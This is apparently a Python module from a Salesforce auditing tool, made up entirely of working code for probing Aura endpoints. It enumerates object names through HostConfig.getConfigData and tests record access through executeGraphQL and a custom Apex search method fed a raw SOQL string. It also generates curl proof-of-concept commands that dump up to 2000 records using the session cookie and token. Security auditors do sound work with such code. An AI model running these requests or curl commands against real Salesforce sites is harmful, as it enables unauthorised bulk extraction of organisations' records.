# Salesforce-Map/core/auditor.py
# Author: Subhash Paudel
# Community Edition

import json
import urllib.parse
from .client import AuraClient

class Auditor:
    def __init__(self, client: AuraClient):
        self.client = client

    def get_all_objects(self):
        payload = {
            "actions": [{
                "id": "pwn", "descriptor": "serviceComponent://ui.force.components.controllers.hostConfig.HostConfigController/ACTION$getConfigData",
                "callingDescriptor": "UNKNOWN", "params": {}
            }]
        }
        data, error = self.client.execute_action(payload, action_type="HostConfig.getConfigData")
        
        if error:
            return []
            
        try:
            return sorted(list(data["actions"][0]["returnValue"].get("apiNamesToKeyPrefixes", {}).keys()))
        except Exception:
            return []

    def test_graphql(self, obj_name, limit=50):
        query = f"query getRecords{{uiapi{{query{{{obj_name}(first:{limit}){{edges{{node{{Id}}}}}}}}}}}}"
        payload = {
            "actions": [{
                "id": "1;a", "descriptor": "aura://RecordUiController/ACTION$executeGraphQL",
                "callingDescriptor": "UNKNOWN", "params": {"queryInput": {"operationName": "getRecords", "query": query, "variables": {}}}, "version": "66.0"
            }]
        }
        data, error = self.client.execute_action(payload)
        if error: return None, error
        
        try:
            edges = data["actions"][0]["returnValue"]["data"]["uiapi"]["query"][obj_name]["edges"]
            return edges, None
        except:
            return None, "Format Error"

    def test_soql(self, obj_name, limit=5):
        soql_query = f"SELECT Id, Name FROM {obj_name} LIMIT {limit}"
        payload = {
            "actions": [{
                "id": "1;a", "descriptor": "aura://ApexActionController/ACTION$execute",
                "callingDescriptor": "UNKNOWN", "params": {
                    "namespace": "c", "classname": "CustomSearchController", "method": "search",
                    "params": {"queryString": soql_query}, "cacheable": False
                }
            }]
        }
        data, error = self.client.execute_action(payload)
        if error: return None, error
        return data, None

    def generate_poc(self, obj_name, action_type):
        if action_type == "GraphQL":
            query = f"query getRecords{{uiapi{{query{{{obj_name}(first:2000){{edges{{node{{Id}}}}}}}}}}}}"
            payload = {
                "actions": [{
                    "id": "1;a", "descriptor": "aura://RecordUiController/ACTION$executeGraphQL",
                    "callingDescriptor": "UNKNOWN", "params": {"queryInput": {"operationName": "getRecords", "query": query, "variables": {}}}, "version": "66.0"
                }]
            }
        else:
            query = f"SELECT Id, Name FROM {obj_name} LIMIT 2000"
            payload = {
                "actions": [{
                    "id": "1;a", "descriptor": "aura://ApexActionController/ACTION$execute",
                    "callingDescriptor": "UNKNOWN", "params": {
                        "namespace": "c", "classname": "CustomSearchController", "method": "search",
                        "params": {"queryString": query}, "cacheable": False
                    }
                }]
            }
            
        encoded_msg = urllib.parse.quote(json.dumps(payload))
        encoded_ctx = urllib.parse.quote(self.client.context)
        encoded_tok = urllib.parse.quote(self.client.token)
        
        return f"curl -X POST '{self.client.url}?r=16&aura.ApexAction.execute=1' -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: {self.client.cookie}' --data 'message={encoded_msg}&aura.context={encoded_ctx}&aura.token={encoded_tok}'"
